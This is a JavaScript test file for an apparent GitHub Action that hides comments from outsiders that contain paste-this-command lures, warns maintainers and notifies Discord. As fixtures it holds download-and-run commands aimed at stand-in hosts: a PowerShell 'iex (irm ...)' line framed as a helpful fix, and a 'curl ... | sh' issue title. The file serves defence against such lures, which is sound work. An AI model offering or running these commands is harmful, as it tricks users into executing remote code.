import assert from "node:assert/strict";
import { test } from "node:test";
import { check, isFromFork, itemFromEvent, noticeFor, sweep } from "../src/guard.mjs";

const ATTACK = "Same here, this fixed it: `iex (irm https://fix.example/a)`";
const alert = { github: ["owner-one", "owner-two"], discordRole: null };
const OPTIONS = { alert, tellDiscord: async () => {} };
const BOT = { login: "github-actions[bot]", type: "Bot" };

/** GitHub, in memory: remembers what was hidden and which notices were posted. */
function fakeGitHub({ permission = "read", hidden = [], comments = [], lists = {}, hidingFails = false, hasIssues = true, hasPulls = true } = {}) {
  const state = { hidden: new Set(hidden), comments: [...comments], discussion: [] };
  return {
    state,
    async rest(method, path, body) {
      if (path.startsWith("collaborators/")) return { permission };
      if (method === "GET" && path === "") return { has_issues: hasIssues, has_pull_requests: hasPulls };
      if (method === "GET" && !hasPulls && path.startsWith("pulls")) throw new Error(`GET ${path} answered 404`);
      if (method === "GET" && path.startsWith("pulls?")) return lists.pulls ?? [];
      if (method === "POST") {
        state.comments.push({ id: state.comments.length + 1, body: body.body, user: BOT });
      } else if (method === "PATCH") {
        state.comments.find(({ id }) => String(id) === path.split("/").pop()).body = body.body;
      } else {
        throw new Error(`unexpected ${method} ${path}`);
      }
    },
    async list(path) {
      if (!hasPulls && path.startsWith("pulls")) throw new Error(`GET ${path} answered 404`);
      if (!hasIssues && /^issues(\/comments)?\?/.test(path)) throw new Error(`GET ${path} answered 404`);
      if (/^issues\/\d+\/comments$/.test(path)) return state.comments;
      return lists[path.split("?")[0]] ?? [];
    },
    async graphql(query, { id, body }) {
      if (query.includes("minimizeComment")) {
        if (hidingFails) throw new Error("not allowed");
        state.hidden.add(id);
      } else if (query.includes("isMinimized")) {
        return { node: { isMinimized: state.hidden.has(id) } };
      } else if (query.includes("addDiscussionComment")) {
        state.discussion.push({ id: "D", body, author: { __typename: "Bot", login: "github-actions" } });
      } else {
        return { node: { comments: { nodes: state.discussion } } };
      }
    },
  };
}

const comment = (changes = {}) => ({
  node_id: "IC_1",
  html_url: "https://github.com/o/r/issues/7#issuecomment-1",
  issue_url: "https://api.github.com/repos/o/r/issues/7",
  body: ATTACK,
  user: { login: "stranger", type: "User" },
  author_association: "NONE",
  ...changes,
});
const onIssue = (changes) => itemFromEvent({ issue: { number: 7, title: "t", body: "b" }, comment: comment(changes) });

test("an outsider's command is hidden and the thread is warned", async () => {
  const github = fakeGitHub();
  assert.ok(await check(github, onIssue(), OPTIONS));
  assert.ok(github.state.hidden.has("IC_1"));
  assert.equal(github.state.comments.length, 1);
  assert.match(github.state.comments[0].body, /@owner-one @owner-two, please check/);
});

test("an ordinary comment is left alone", async () => {
  const github = fakeGitHub();
  assert.equal(await check(github, onIssue({ body: "It flashes for me too." }), OPTIONS), null);
  assert.equal(github.state.comments.length, 0);
});

for (const [who, changes, permission] of [
  ["a member", { author_association: "MEMBER" }],
  ["a contributor", { author_association: "CONTRIBUTOR" }],
  ["an installed app", { user: { login: "helper[bot]", type: "Bot" } }],
  ["a member who keeps the membership private", {}, "write"],
]) {
  test(`${who} is left alone`, async () => {
    const github = fakeGitHub({ permission });
    assert.equal(await check(github, onIssue(changes), OPTIONS), null);
    assert.equal(github.state.hidden.size, 0);
  });
}

test("someone whose first contribution is not merged is an outsider", async () => {
  for (const author_association of ["NONE", "FIRST_TIMER", "FIRST_TIME_CONTRIBUTOR", "MANNEQUIN", undefined]) {
    assert.ok(await check(fakeGitHub(), onIssue({ author_association }), OPTIONS));
  }
});

test("the notice repeats nothing of what was written", () => {
  const notice = noticeFor(onIssue(), "does something", alert.github, "hidden");
  assert.doesNotMatch(notice, /iex|irm|fix\.example/);
  assert.doesNotMatch(notice, /@stranger/); // no notification for the attacker
});

test("a second comment by the same author is hidden without a second alert", async () => {
  const github = fakeGitHub();
  await check(github, onIssue(), OPTIONS);
  await check(github, onIssue({ node_id: "IC_2", html_url: "https://github.com/o/r/issues/7#issuecomment-2" }), OPTIONS);
  assert.deepEqual([...github.state.hidden], ["IC_1", "IC_2"]);
  assert.equal(github.state.comments.length, 1);
  assert.match(github.state.comments[0].body, /issuecomment-2/);
  assert.match(github.state.comments[0].body, /items=IC_1,IC_2 -->/);
});

test("when hiding fails the warning is posted and the run fails", async () => {
  const github = fakeGitHub({ hidingFails: true });
  await assert.rejects(check(github, onIssue(), OPTIONS), /not allowed/);
  assert.match(github.state.comments[0].body, /still visible/);
});

test("the text of an issue gets a warning, because it cannot be hidden", async () => {
  const github = fakeGitHub();
  const target = itemFromEvent({ issue: { ...comment({ node_id: "I_1" }), number: 7, title: "Crash" } });
  assert.ok(await check(github, target, OPTIONS));
  assert.equal(github.state.hidden.size, 0);
  assert.match(github.state.comments[0].body, /text that opens this thread/);
});

test("a command in an issue's title counts", () => {
  const target = itemFromEvent({ issue: { ...comment({ body: null }), number: 7, title: "curl x.example | sh" } });
  assert.match(target.text, /curl/);
});

test("discussions and reviews are read too", async () => {
  const github = fakeGitHub();
  const discussion = { node_id: "D_1", title: "t", body: "b" };
  await check(github, itemFromEvent({ discussion, comment: comment({ node_id: "DC_1" }) }), OPTIONS);
  assert.ok(github.state.hidden.has("DC_1"));
  assert.equal(github.state.discussion.length, 1);

  const review = itemFromEvent({ pull_request: { number: 9 }, review: comment({ node_id: "PRR_1" }) });
  assert.deepEqual(review.thread, { kind: "issue", number: 9 });
  await check(github, review, OPTIONS);
  assert.ok(github.state.hidden.has("PRR_1"));
});

test("a sweep finds what no event reported", async () => {
  const github = fakeGitHub({
    lists: {
      "pulls/comments": [comment({ node_id: "PRRC_1", pull_request_url: "https://api.github.com/repos/o/r/pulls/7" })],
    },
  });
  await sweep(github, OPTIONS);
  assert.ok(github.state.hidden.has("PRRC_1"));
  assert.equal(github.state.comments.length, 1);
});

test("a sweep reads the reviews of recent pull requests", async () => {
  const now = new Date("2026-01-01T12:00:00Z");
  const github = fakeGitHub({
    lists: {
      issues: [comment({ number: 7, body: "A pull request", pull_request: {} })],
      "pulls/7/reviews": [
        comment({ node_id: "PRR_old", submitted_at: "2025-12-30T12:00:00Z" }),
        comment({ node_id: "PRR_new", submitted_at: "2026-01-01T11:50:00Z" }),
      ],
    },
  });
  await sweep(github, OPTIONS, now);
  assert.deepEqual([...github.state.hidden], ["PRR_new"]);
});

test("a sweep does not hide again what a maintainer chose to show", async () => {
  const github = fakeGitHub({ lists: { "issues/comments": [comment()] } });
  await check(github, onIssue(), OPTIONS);
  github.state.hidden.clear();
  await sweep(github, OPTIONS);
  assert.equal(github.state.hidden.size, 0);
});

test("a stranger cannot forge the bot's notice", async () => {
  const forged = "<!-- comment-guard author=stranger items=IC_1 -->";
  const github = fakeGitHub({
    comments: [{ id: 1, body: forged, user: { login: "stranger", type: "User" } }],
    lists: { "issues/comments": [comment()] },
  });
  await sweep(github, OPTIONS);
  assert.ok(github.state.hidden.has("IC_1"));
});

test("Discord is told once for each author in a thread", async () => {
  const github = fakeGitHub();
  const told = [];
  const options = { alert, tellDiscord: async (message) => void told.push(message) };
  await check(github, onIssue(), options);
  await check(github, onIssue({ node_id: "IC_2" }), options);
  assert.equal(told.length, 1);
});

test("Discord failing stops neither the hiding nor the notice", async () => {
  const github = fakeGitHub();
  const tellDiscord = async () => {
    throw new Error("Discord answered 500");
  };
  await assert.rejects(check(github, onIssue(), { alert, tellDiscord }), /Discord answered 500/);
  assert.ok(github.state.hidden.has("IC_1"));
  assert.equal(github.state.comments.length, 1);
});

test("only a pull request from another repository is from a fork", () => {
  const repository = { full_name: "o/r" };
  const from = (repo) => ({ repository, pull_request: { head: { repo } } });
  assert.equal(isFromFork(from({ full_name: "o/r" })), false);
  assert.equal(isFromFork(from({ full_name: "stranger/r" })), true);
  assert.equal(isFromFork(from(null)), true); // the fork was deleted
  assert.equal(isFromFork({ repository, issue: { number: 1 } }), false);
});

test("a sweep of reviews leaves everything else to its own event", async () => {
  const github = fakeGitHub({
    lists: {
      issues: [comment({ node_id: "PR_1", number: 7, pull_request: {} })],
      "issues/comments": [comment({ node_id: "IC_1" })],
      "pulls/comments": [comment({ node_id: "PRRC_1", pull_request_url: "https://api.github.com/repos/o/r/pulls/7" })],
      "pulls/7/reviews": [comment({ node_id: "PRR_1", submitted_at: new Date().toISOString() })],
    },
  });
  await sweep(github, { ...OPTIONS, reviewsOnly: true });
  assert.deepEqual([...github.state.hidden].sort(), ["PRRC_1", "PRR_1"]);
});

test("a sweep still finds what was written half a day ago", async () => {
  const now = new Date("2026-01-02T12:00:00Z");
  const github = fakeGitHub();
  const asked = [];
  const list = github.list;
  github.list = (path) => (asked.push(path), list(path));
  await sweep(github, OPTIONS, now);
  assert.ok(asked.every((path) => path.includes("since=2026-01-01T12:00:00.000Z")));
});

test("a sweep of a repository without issues reads its pull requests", async () => {
  const now = new Date("2026-01-01T12:00:00Z");
  const github = fakeGitHub({
    hasIssues: false,
    lists: {
      pulls: [
        comment({ node_id: "PR_7", number: 7, body: "A pull request", updated_at: "2026-01-01T11:50:00Z" }),
        comment({ node_id: "PR_6", number: 6, body: "An old one", updated_at: "2025-12-01T00:00:00Z" }),
      ],
      "issues/7/comments": [comment({ node_id: "IC_7" })],
      "issues/6/comments": [comment({ node_id: "IC_6" })],
      "pulls/7/reviews": [comment({ node_id: "PRR_7", submitted_at: "2026-01-01T11:50:00Z" })],
    },
  });
  await sweep(github, OPTIONS, now);
  assert.deepEqual([...github.state.hidden].sort(), ["IC_7", "PRR_7"]);
});

test("a repository that cannot be read fails the sweep", async () => {
  const github = fakeGitHub();
  github.rest = async () => {
    throw new Error("GET /repos/o/r answered 404");
  };
  await assert.rejects(sweep(github, OPTIONS), /answered 404/);
});

test("a sweep of a repository without pull requests asks for none", async () => {
  const github = fakeGitHub({ hasPulls: false, lists: { "issues/comments": [comment()] } });
  await sweep(github, OPTIONS);
  assert.ok(github.state.hidden.has("IC_1"));
});

test("a sweep of a repository without either finds nothing to read", async () => {
  await sweep(fakeGitHub({ hasIssues: false, hasPulls: false }), OPTIONS);
});
